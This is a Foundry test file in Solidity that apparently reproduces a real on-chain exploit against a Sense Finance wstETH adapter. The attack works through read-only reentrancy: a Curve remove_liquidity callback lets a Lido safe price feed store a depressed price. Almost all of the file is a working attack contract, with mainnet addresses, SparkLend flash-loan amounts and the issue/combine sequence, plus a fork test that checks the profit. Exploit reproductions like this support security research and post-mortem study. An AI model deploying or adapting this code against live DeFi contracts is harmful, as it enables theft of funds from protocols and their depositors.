// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~1.3K USD (Sense wstETH adapter -0.6892 wstETH, +0.25 WETH sponsor stake; attacker +0.4806 wstETH + 0.0112 WETH)
// Attacker : https://etherscan.io/address/0x64c0d6c4868ae2da060ef9ef7a059fb878a1e68b
// Attack Contract : https://etherscan.io/address/0x16b48b96c0168523f8296a2320ccb6f8f6994ef0
// Vulnerable Contract : https://etherscan.io/address/0xab55bf4dfbf469ebfe082b7872557d1f87692fe6 (Lido stETH safe price feed, proxy)
// Victim : https://etherscan.io/address/0x36c744dd2916e9e04173bee9d93d554f955a999d (Sense Finance wstETH adapter)
// Attack Tx : https://etherscan.io/tx/0x42209bb2e5ca0622f9540623331e500aff7886ebe67b0c467cc784eca0c7edb6 (block 26731346, index 0)

// @Analysis
// The adapter's scale is safe_price_value() * stEthPerToken. safe_price_value is stored by anyone calling
// update_safe_price(), which reads get_dy of the Curve stETH/ETH pool. While remove_liquidity is sending ETH, the pool is
// in the middle of updating its balances (read-only reentrancy), so a price stored from the ETH receive callback is
// too low (0.9583 instead of 0.999).
// 1. Flash loan WETH and wstETH from SparkLend, add_liquidity, remove_liquidity; in receive() store the low price.
// 2. Sponsor a new series (0.25 WETH stake), then store the normal price again.
// 3. issue() PT/YT with wstETH at the normal scale.
// 4. Repeat step 1 to store the low price, then combine(): the same PT/YT redeem for more wstETH (17.99 for 17.30).
// The amounts are those of the on-chain transaction. The wstETH and WETH gains equal the on-chain transfers to the wei.
// Related post-mortem by Sense (2022, stale stETH price feed):
// https://medium.com/sensefinance/post-mortem-stale-steth-price-feed-in-a7-c70d648bef89

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IWstETH is IERC20 {
    function wrap(uint256) external returns (uint256);
    function unwrap(uint256) external returns (uint256);
}

interface ICurvePool {
    function add_liquidity(uint256[2] calldata amounts, uint256 minMint) external payable returns (uint256);
    function remove_liquidity(uint256 amount, uint256[2] calldata minAmounts) external returns (uint256[2] memory);
    function exchange(int128 i, int128 j, uint256 dx, uint256 minDy) external payable returns (uint256);
}

interface ISafePriceFeed {
    function update_safe_price() external returns (uint256);
    function safe_price_value() external view returns (uint256);
}

interface IPeriphery {
    function sponsorSeries(address adapter, uint256 maturity, bool withPool) external returns (address pt, address yt);
}

interface IDivider {
    function issue(address adapter, uint256 maturity, uint256 uBal) external returns (uint256);
    function combine(address adapter, uint256 maturity, uint256 uBal) external returns (uint256);
}

interface ILendingPool {
    function flashLoan(
        address receiver,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20 constant STETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
IWstETH constant WSTETH = IWstETH(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
ICurvePool constant CURVE = ICurvePool(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
ISafePriceFeed constant FEED = ISafePriceFeed(0xAb55Bf4DfBf469ebfe082b7872557D1F87692Fe6);
IPeriphery constant PERIPHERY = IPeriphery(0xAe90a191999DfA22d42c2D704f4712D6eb3cB0B3);
IDivider constant DIVIDER = IDivider(0x86bA3E96Be68563E41c2f5769F1AF9fAf758e6E0);
ILendingPool constant SPARK = ILendingPool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
address constant ADAPTER = 0x36c744Dd2916E9E04173Bee9d93D554f955a999d;
uint256 constant MATURITY = 1_801_440_000;

contract SenseAttacker {
    address immutable owner = msg.sender;

    uint256 constant FLASH_WETH = 0x13bf413985fd42fb77d5;
    uint256 constant FLASH_WSTETH = 0x1efa8fd61e286e3b0f97;
    uint256 constant SPONSOR_STAKE = 0.25 ether;

    function attack() external {
        address[] memory assets = new address[](2);
        (assets[0], assets[1]) = (address(WETH), address(WSTETH));
        uint256[] memory amounts = new uint256[](2);
        (amounts[0], amounts[1]) = (FLASH_WETH, FLASH_WSTETH);
        SPARK.flashLoan(address(this), assets, amounts, new uint256[](2), address(this), "", 0);

        WSTETH.transfer(owner, WSTETH.balanceOf(address(this)));
        WETH.transfer(owner, WETH.balanceOf(address(this)));
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(SPARK));
        WETH.approve(address(SPARK), type(uint256).max);
        WSTETH.approve(address(SPARK), type(uint256).max);
        WSTETH.approve(address(DIVIDER), type(uint256).max);
        WETH.approve(address(PERIPHERY), SPONSOR_STAKE);
        STETH.approve(address(CURVE), type(uint256).max);
        STETH.approve(address(WSTETH), type(uint256).max);

        WETH.withdraw(FLASH_WETH - SPONSOR_STAKE);
        WSTETH.unwrap(0x1ef99fbd40b2d7b6b3c7);

        // 1. store the low price
        distort(0x13bf3dbdcad1b45bf7d5, 0x26d17f65170561e971bd);
        emit log_price("stored price inside remove_liquidity", FEED.safe_price_value());

        // 2. new series, then store the normal price again
        PERIPHERY.sponsorSeries(ADAPTER, MATURITY, false);
        FEED.update_safe_price();
        emit log_price("stored price after remove_liquidity", FEED.safe_price_value());

        // 3. issue at the normal scale
        uint256 pt = DIVIDER.issue(ADAPTER, MATURITY, 0xf018dd7596845bd0);

        // 4. store the low price again and combine
        distort(address(this).balance, STETH.balanceOf(address(this)));
        emit log_price("stored price before combine", FEED.safe_price_value());
        uint256 uBal = DIVIDER.combine(ADAPTER, MATURITY, pt);
        emit log_price("wstETH from combine", uBal);

        // repay: ETH and stETH back to the flash loaned assets, the WETH shortfall bought with wstETH
        WETH.deposit{value: address(this).balance}();
        WSTETH.wrap(STETH.balanceOf(address(this)));
        WSTETH.unwrap(0x02e5465b950f3858);
        CURVE.exchange(1, 0, STETH.balanceOf(address(this)), 0);
        WETH.deposit{value: address(this).balance}();
        return true;
    }

    function distort(uint256 ethAmount, uint256 stEthAmount) internal {
        uint256 lp = CURVE.add_liquidity{value: ethAmount}([ethAmount, stEthAmount], 0);
        CURVE.remove_liquidity(lp, [uint256(0), 0]);
    }

    event log_price(string when, uint256 value);

    receive() external payable {
        // the ETH leg of remove_liquidity; the final exchange also pays ETH from the pool, but under 1 ETH
        if (msg.sender == address(CURVE) && msg.value > 1000 ether) FEED.update_safe_price();
    }
}

contract SenseSafePriceExploit is Test {
    uint256 constant PROFIT_WSTETH = 0x06ab1e5c00ee2e1c; // on-chain transfer to the attacker
    uint256 constant PROFIT_WETH = 0x0027f07bc856f22f; // on-chain transfer to the attacker

    function setUp() public {
        // The attack is transaction 0 of its block, so the parent block's end state is its pre-state.
        vm.createSelectFork("mainnet", 26_731_345);
        vm.roll(26_731_346);
        vm.warp(0x6b32cd03);
    }

    function testExploit() public {
        uint256 wstBefore = WSTETH.balanceOf(address(this));
        uint256 wethBefore = WETH.balanceOf(address(this));
        uint256 adapterBefore = WSTETH.balanceOf(ADAPTER);

        new SenseAttacker{salt: keccak256("SenseFinance")}().attack(); // salted: the default address holds ETH on mainnet

        uint256 wstProfit = WSTETH.balanceOf(address(this)) - wstBefore;
        uint256 wethProfit = WETH.balanceOf(address(this)) - wethBefore;
        emit log_named_decimal_uint("attacker wstETH profit", wstProfit, 18);
        emit log_named_decimal_uint("attacker WETH profit", wethProfit, 18);
        emit log_named_decimal_uint("adapter wstETH loss", adapterBefore - WSTETH.balanceOf(ADAPTER), 18);
        assertEq(wstProfit, PROFIT_WSTETH, "wstETH profit equals the on-chain transfer");
        assertEq(wethProfit, PROFIT_WETH, "WETH profit equals the on-chain transfer");
    }
}
